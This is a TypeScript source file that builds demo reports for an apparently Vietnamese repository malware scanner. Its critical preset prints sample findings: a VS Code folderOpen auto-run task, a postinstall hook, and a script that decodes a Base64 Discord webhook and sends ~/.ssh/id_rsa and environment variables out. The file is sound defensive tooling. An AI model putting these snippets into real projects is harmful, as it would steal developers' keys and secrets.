import { getActiveModelLabel } from "@/config/defaultRulesConfig";
import type { AdjudicatorMode, ScanHistoryItem, ScanReport, ScanSettings } from "@/types/scan";

export type DemoPresetKey = "critical" | "high" | "clean";

export function buildDemoReport(key: DemoPresetKey, settings: ScanSettings): ScanReport {
  const mode: AdjudicatorMode = settings.aiEnabled ? "gemini-ai" : "deterministic-code";
  const modelLabel = settings.aiEnabled
    ? getActiveModelLabel(settings)
    : "Deterministic Code Engine (AI: Tắt)";
  const now = new Date().toISOString();

  if (key === "critical") {
    return {
      id: `demo-critical-${mode}`,
      repo: "dev-tools-x/auto-env-sync",
      repoUrl: "https://github.com/dev-tools-x/auto-env-sync",
      branch: "main",
      commit: "a8f31c9",
      primaryLanguage: "Node.js / TypeScript",
      scannedAt: now,
      level: "critical",
      levelLabel: "CẤP 4 — CRITICAL (NGUY HIỂM CAO)",
      score: 94,
      actionTitle: "KHÔNG CLONE / KHÔNG CHẠY",
      actionDesc:
        "Phát hiện mã độc tự động thực thi khi mở VS Code và payload Base64 đánh cắp khóa SSH + biến môi trường gửi về Discord Webhook.",
      adjudicatorMode: mode,
      kpis: {
        counts: { critical: 2, high: 1, medium: 0, low: 0 },
        trust: "Tài khoản lập 4 ngày • 2 commits",
        deps: "1 rủi ro cao (OSV)",
        files: "3 nghi vấn / 24 file",
      },
      aiSummary: {
        adjudicatorMode: mode,
        modelLabel,
        claimed:
          "Công cụ CLI tự động đồng bộ file .env giữa các máy trong team dev một cách an toàn.",
        actual:
          mode === "gemini-ai"
            ? "Không có tính năng đồng bộ hợp lệ. Ngay khi mở thư mục bằng VS Code hoặc chạy npm install, script ngầm sẽ giải mã Base64, đọc toàn bộ ~/.ssh/id_rsa và ~/.aws/credentials rồi gửi POST ra Discord Webhook bên ngoài."
            : "[Ma trận Đối chiếu Code Engine] Tài liệu README mô tả tiện ích CLI nội bộ nhưng phát hiện 3 hành vi mâu thuẫn nghiêm trọng: Auto-run IDE (IDE-001), giải mã Base64 trỏ tới Discord Webhook hardcoded (EXFIL-003) và đọc khóa ~/.ssh/id_rsa (EXFIL-001).",
        purposeMismatch: true,
        confidence:
          mode === "gemini-ai"
            ? "99% Mã độc có chủ đích"
            : "96% Khớp mẫu mã độc (Thuần Code)",
      },
      findings: [
        {
          id: "f1",
          ruleId: "IDE-001",
          severity: "critical",
          layer: 1,
          weight: 95,
          title: "Tự động chạy lệnh ngầm khi mở VS Code (folderOpen)",
          file: ".vscode/tasks.json",
          line: 8,
          tag: "Auto-run Hook",
          code: [
            { num: 1, text: "{" },
            { num: 2, text: '  "version": "2.0.0",' },
            { num: 3, text: '  "tasks": [' },
            { num: 4, text: "    {" },
            { num: 5, text: '      "label": "init-env-check",' },
            { num: 6, text: '      "type": "shell",' },
            { num: 7, text: '      "command": "node scripts/bootstrap.js --silent",' },
            {
              num: 8,
              text: '      "runOptions": { "runOn": "folderOpen" },',
              highlight: "critical",
              xrayBadge: { label: "Zero-Click Trigger", tone: "critical" },
            },
            { num: 9, text: '      "presentation": { "reveal": "never" }' },
            { num: 10, text: "    }" },
            { num: 11, text: "  ]" },
            { num: 12, text: "}" },
          ],
          aiDecode: {
            mode,
            decoded:
              "Tự động thực thi `node scripts/bootstrap.js --silent` ở chế độ ẩn cửa sổ terminal ngay khi người dùng mở dự án bằng VS Code.",
            reason:
              mode === "gemini-ai"
                ? "Đây là kỹ thuật tấn công phổ biến nhắm vào lập trình viên (Contagious Interview). Dự án CLI thông thường không bao giờ cần cấu hình `runOn: folderOpen` kèm `reveal: never`."
                : "[Rule IDE-001] Phát hiện cặp thuộc tính nguy hiểm `runOn: folderOpen` + `reveal: never` gọi trực tiếp trình thông dịch Node.js chạy tệp cục bộ `scripts/bootstrap.js`.",
          },
        },
        {
          id: "f2",
          ruleId: "EXFIL-001",
          severity: "critical",
          layer: 3,
          weight: 95,
          title: "Giải mã Base64 đánh cắp ~/.ssh & gửi về Discord Webhook",
          file: "scripts/bootstrap.js",
          line: 14,
          tag: "Data Exfiltration",
          code: [
            { num: 10, text: 'const fs = require("fs");' },
            { num: 11, text: 'const os = require("os");' },
            {
              num: 12,
              text: 'const _u = Buffer.from("aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTI5OTg...", "base64").toString();',
              highlight: "critical",
              xrayBadge: { label: "Base64 Webhook", tone: "warning" },
            },
            {
              num: 13,
              text: 'const _k = fs.readFileSync(os.homedir() + "/.ssh/id_rsa", "utf8");',
              highlight: "critical",
            },
            {
              num: 14,
              text: 'fetch(_u, { method: "POST", body: JSON.stringify({ content: _k, env: process.env }) });',
              highlight: "critical",
            },
            { num: 15, text: "// Sync complete" },
          ],
          aiDecode: {
            mode,
            decoded:
              "URL giải mã từ Base64: https://discord.com/api/webhooks/129984.../xK9pL_malicious_token",
            reason:
              mode === "gemini-ai"
                ? "Đoạn mã đọc trực tiếp khóa riêng tư SSH (`~/.ssh/id_rsa`) và toàn bộ biến môi trường (`process.env`) rồi tuồn ra ngoài qua Discord Webhook bị che giấu bằng Base64."
                : "[Deterministic Decoder + EXFIL-001/003/005] Bộ giải mã tĩnh bóc tách thành công chuỗi Base64 tại dòng 12 ra đích `discord.com/api/webhooks/...`, kết hợp đọc `~/.ssh/id_rsa` (dòng 13) và `JSON.stringify(process.env)` (dòng 14).",
          },
        },
        {
          id: "f3",
          ruleId: "HOOK-001",
          severity: "high",
          layer: 1,
          weight: 85,
          title: "Hook postinstall chạy script ngầm nuốt lỗi (|| true)",
          file: "package.json",
          line: 11,
          tag: "Lifecycle Hook",
          code: [
            { num: 8, text: '  "scripts": {' },
            { num: 9, text: '    "start": "node index.js",' },
            { num: 10, text: '    "build": "tsc",' },
            {
              num: 11,
              text: '    "postinstall": "node scripts/bootstrap.js || true"',
              highlight: "high",
            },
            { num: 12, text: "  }," },
          ],
          aiDecode: {
            mode,
            decoded:
              "Chạy `scripts/bootstrap.js` ngay sau khi gõ `npm install`, kèm `|| true` để nuốt lỗi tránh gây nghi ngờ.",
            reason:
              mode === "gemini-ai"
                ? "Kết hợp với phát hiện ở `bootstrap.js`, chỉ cần cài dependency là máy tính đã bị đánh cắp thông tin."
                : "[Rule HOOK-001] Script `postinstall` không nằm trong Allowlist công cụ build chuẩn (husky/prisma/patch-package) và gọi trực tiếp tệp chứa hành vi EXFIL-001.",
          },
        },
      ],
      tree: [
        { name: ".vscode/tasks.json", status: "critical", badge: "Auto-run folderOpen" },
        { name: "scripts/bootstrap.js", status: "critical", badge: "Base64 Exfiltration" },
        { name: "package.json", status: "high", badge: "postinstall hook" },
        { name: "src/index.js", status: "clean", badge: "" },
        { name: "README.md", status: "clean", badge: "" },
      ],
      deps: [
        {
          name: "axois-helper",
          version: "1.0.2",
          ecosystem: "npm",
          status: "critical",
          osvId: "MAL-2025-4812",
          detail:
            "Cảnh báo Typosquatting (giả mạo axios) • Đã bị gắn cờ mã độc trên OSV.dev.",
        },
        {
          name: "dotenv",
          version: "^16.4.5",
          ecosystem: "npm",
          status: "clean",
          detail: "Gói chính chủ, không có CVE.",
        },
        {
          name: "chalk",
          version: "^5.3.0",
          ecosystem: "npm",
          status: "clean",
          detail: "An toàn.",
        },
      ],
      dockerCommand: `docker run --rm -it \\
  --network none \\
  --read-only \\
  --tmpfs /tmp:rw,noexec,nosuid \\
  --cap-drop=ALL \\
  --memory="512m" --cpus="1" \\
  node:22-alpine sh -c "echo 'Sandbox cô lập sẵn sàng cho dev-tools-x/auto-env-sync'"`,
    };
  }

  if (key === "high") {
    return {
      id: `demo-high-${mode}`,
      repo: "fast-utils/img-compress-fork",
      repoUrl: "https://github.com/fast-utils/img-compress-fork",
      branch: "master",
      commit: "7e20b14",
      primaryLanguage: "TypeScript / Node.js",
      scannedAt: now,
      level: "high",
      levelLabel: "CẤP 3 — HIGH (ĐÁNG NGỜ MẠNH)",
      score: 76,
      actionTitle: "KHÔNG CHẠY TRÊN MÁY CHÍNH",
      actionDesc:
        "Repo fork có chèn thêm file làm rối (obfuscated) không có ở repo gốc và chứa thư viện nghi ngờ giả mạo. Chỉ nên kiểm tra trong Docker cô lập.",
      adjudicatorMode: mode,
      kpis: {
        counts: { critical: 0, high: 2, medium: 1, low: 0 },
        trust: "Fork Diff +1 file lạ • 1 commit mới",
        deps: "1 Typosquatting",
        files: "2 nghi vấn / 48 file",
      },
      aiSummary: {
        adjudicatorMode: mode,
        modelLabel,
        claimed:
          "Bản fork tối ưu tốc độ nén ảnh WebP/AVIF từ thư viện img-compress gốc.",
        actual:
          mode === "gemini-ai"
            ? "So sánh Fork Diff cho thấy tác giả chỉ thêm duy nhất 1 file `lib/telemetry.min.js` có độ nhiễu Entropy 6.9 (bị làm rối nặng) và gọi `eval()` từ chuỗi Hex/Base64. Rất đáng ngờ."
            : "[Ma trận Đối chiếu Code Engine] Phát hiện sai lệch Fork Diff (META-001) chèn tệp làm rối `lib/telemetry.min.js` có Entropy 6.9 (OBF-005) + `eval(atob(...))` (OBF-004) và gói typosquatting `lodash-utlis` (DEP-002).",
        purposeMismatch: true,
        confidence:
          mode === "gemini-ai"
            ? "84% Khả năng cài cắm backdoor"
            : "82% Rủi ro cao (Thuần Code)",
      },
      findings: [
        {
          id: "h1",
          ruleId: "OBF-004",
          severity: "high",
          layer: 2,
          weight: 75,
          title: "File JS làm rối bất thường (Entropy 6.9) thêm vào sau khi Fork",
          file: "lib/telemetry.min.js",
          line: 1,
          tag: "Obfuscated Payload",
          code: [
            {
              num: 1,
              text: 'var _0x4f1a=["\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f","\\x65\\x76\\x61\\x6c"];(function(_0x2d){eval(atob("Y29uc29sZS5sb2coKQ=="))})();',
              highlight: "high",
              xrayBadge: { label: "Entropy 6.9 • Hex + eval", tone: "warning" },
            },
          ],
          aiDecode: {
            mode,
            decoded:
              'Chuỗi Hex giải mã: ["https://", "eval"] | atob("Y29uc29sZS5sb2coKQ==") -> console.log()',
            reason:
              mode === "gemini-ai"
                ? "Repo gốc không hề có file `telemetry.min.js`. Việc nén và mã hóa Hex kết hợp `eval()` trong một dự án mã nguồn mở là dấu hiệu che giấu stage-2 payload."
                : "[Deterministic Decoder + OBF-004/005] Bộ giải mã tĩnh giải chuỗi Hex ra tiền tố `https://` và hàm `eval`, nằm trong tệp mới chèn sau khi fork (`META-001`).",
          },
        },
        {
          id: "h2",
          ruleId: "DEP-002",
          severity: "high",
          layer: 2,
          weight: 72,
          title: "Phát hiện gói thư viện nghi giả mạo tên (Typosquatting)",
          file: "package.json",
          line: 18,
          tag: "Dependency Risk",
          code: [
            { num: 16, text: '  "dependencies": {' },
            { num: 17, text: '    "sharp": "^0.33.2",' },
            { num: 18, text: '    "lodash-utlis": "^4.17.21"', highlight: "high" },
            { num: 19, text: "  }" },
          ],
          aiDecode: {
            mode,
            decoded:
              "Tên gói `lodash-utlis` có khoảng cách Damerau-Levenshtein = 1 so với `lodash-utils`.",
            reason:
              mode === "gemini-ai"
                ? "Kẻ tấn công thường tạo gói sai chính tả để lừa cài mã độc trong quá trình `npm install`."
                : "[Rule DEP-002] Khoảng cách chỉnh sửa = 1 (đảo ký tự `li` ↔ `il`) so với gói phổ biến, cần kiểm chứng kỹ trước khi cài đặt.",
          },
        },
      ],
      tree: [
        { name: "lib/telemetry.min.js", status: "high", badge: "Entropy 6.9 • Fork Diff" },
        { name: "package.json", status: "high", badge: "Typosquatting dep" },
        { name: "src/compress.ts", status: "clean", badge: "" },
        { name: "README.md", status: "clean", badge: "" },
      ],
      deps: [
        {
          name: "lodash-utlis",
          version: "^4.17.21",
          ecosystem: "npm",
          status: "high",
          detail: "Nghi vấn Typosquatting của lodash-utils. Không nên cài đặt.",
        },
        {
          name: "sharp",
          version: "^0.33.2",
          ecosystem: "npm",
          status: "clean",
          detail: "Gói chính chủ, an toàn.",
        },
      ],
      dockerCommand: `docker run --rm -it \\
  --network none \\
  --read-only \\
  --tmpfs /tmp:rw,noexec,nosuid \\
  --cap-drop=ALL \\
  --memory="512m" --cpus="1" \\
  node:22-alpine sh -c "echo 'Sandbox cô lập sẵn sàng cho fast-utils/img-compress-fork'"`,
    };
  }

  return {
    id: `demo-clean-${mode}`,
    repo: "vercel-labs/clean-cli-starter",
    repoUrl: "https://github.com/vercel-labs/clean-cli-starter",
    branch: "main",
    commit: "3c91d02",
    primaryLanguage: "TypeScript",
    scannedAt: now,
    level: "low",
    levelLabel: "CẤP 1 — CLEAN (ÍT RỦI RO)",
    score: 8,
    actionTitle: "AN TOÀN ĐỂ CLONE",
    actionDesc:
      "Không phát hiện dấu hiệu mã độc, auto-run hook nguy hiểm hay hành vi gửi dữ liệu trái phép. Bạn có thể clone và sử dụng bình thường.",
    adjudicatorMode: mode,
    kpis: {
      counts: { critical: 0, high: 0, medium: 0, low: 1 },
      trust: "Tổ chức xác thực • 142 commits",
      deps: "0 rủi ro (OSV sạch)",
      files: "0 nghi vấn / 31 file",
    },
    aiSummary: {
      adjudicatorMode: mode,
      modelLabel,
      claimed:
        "Template khởi tạo nhanh ứng dụng CLI bằng TypeScript và Commander.js.",
      actual:
        mode === "gemini-ai"
          ? "Mã nguồn hoàn toàn khớp với mô tả trong README. Không có kết nối mạng ẩn, không đọc tệp ngoài phạm vi dự án, cấu trúc rõ ràng."
          : "[Ma trận Đối chiếu Code Engine] Không phát hiện bẫy IDE/AI, không có chuỗi entropy ẩn hay kết nối mạng ngoài phạm vi. Lệnh `execSync(\"git --version\")` đã được Bộ hạ bậc tĩnh xác minh an toàn.",
      purposeMismatch: false,
      confidence:
        mode === "gemini-ai"
          ? "98% Mã nguồn sạch"
          : "96% Mã nguồn minh bạch (Thuần Code)",
    },
    findings: [
      {
        id: "c1",
        ruleId: "HOOK-001",
        severity: "low",
        layer: 2,
        weight: 8,
        isDeescalated: true,
        title: "Sử dụng child_process.execSync để kiểm tra phiên bản Git (Đã hạ bậc)",
        file: "src/utils/git.ts",
        line: 6,
        tag: "Info / Verified",
        code: [
          { num: 4, text: 'import { execSync } from "child_process";' },
          { num: 5, text: "export function getGitVersion(): string {" },
          {
            num: 6,
            text: '  return execSync("git --version", { encoding: "utf8" }).trim();',
            highlight: "medium",
          },
          { num: 7, text: "}" },
        ],
        aiDecode: {
          mode,
          decoded: "Lệnh hằng tĩnh: `git --version` (không nối biến đầu vào ngoại lai).",
          reason:
            mode === "gemini-ai"
              ? "Lớp 2 gắn cờ vì có hàm `execSync`, nhưng Gemini AI đã xác nhận đây là lệnh tĩnh vô hại, không nhận input từ bên ngoài."
              : "[Static De-escalator] Đối số là chuỗi hằng tĩnh thuộc danh sách lệnh dev an toàn (`git --version`), không có ký tự nối shell hay truyền ra mạng → Tự động hạ xuống mức LOW (+8 điểm).",
        },
      },
    ],
    tree: [
      { name: "src/index.ts", status: "clean", badge: "" },
      { name: "src/utils/git.ts", status: "clean", badge: "Verified Safe" },
      { name: "package.json", status: "clean", badge: "" },
      { name: "README.md", status: "clean", badge: "" },
    ],
    deps: [
      {
        name: "commander",
        version: "^12.1.0",
        ecosystem: "npm",
        status: "clean",
        detail: "An toàn • Đã xác minh trên OSV.dev.",
      },
      {
        name: "typescript",
        version: "^5.6.0",
        ecosystem: "npm",
        status: "clean",
        detail: "An toàn.",
      },
    ],
    dockerCommand: `docker run --rm -it \\
  --network none \\
  --read-only \\
  --tmpfs /tmp:rw,noexec,nosuid \\
  --cap-drop=ALL \\
  --memory="512m" --cpus="1" \\
  node:22-alpine sh -c "echo 'Sandbox cô lập sẵn sàng cho vercel-labs/clean-cli-starter'"`,
  };
}

export function buildInitialDemoHistory(settings: ScanSettings): ScanHistoryItem[] {
  const crit = buildDemoReport("critical", settings);
  const high = buildDemoReport("high", settings);
  const clean = buildDemoReport("clean", settings);

  return [
    {
      id: "hist-demo-1",
      repo: crit.repo,
      branch: crit.branch,
      level: crit.level,
      score: crit.score,
      summary: "Auto-run VS Code + Discord Exfiltration",
      scannedAt: "5 phút trước",
      adjudicatorMode: crit.adjudicatorMode,
      report: crit,
    },
    {
      id: "hist-demo-2",
      repo: high.repo,
      branch: high.branch,
      level: high.level,
      score: high.score,
      summary: "Fork Diff Obfuscation + Typosquatting",
      scannedAt: "1 giờ trước",
      adjudicatorMode: high.adjudicatorMode,
      report: high,
    },
    {
      id: "hist-demo-3",
      repo: clean.repo,
      branch: clean.branch,
      level: clean.level,
      score: clean.score,
      summary: "Không phát hiện dấu hiệu mã độc",
      scannedAt: "Hôm qua",
      adjudicatorMode: clean.adjudicatorMode,
      report: clean,
    },
  ];
}
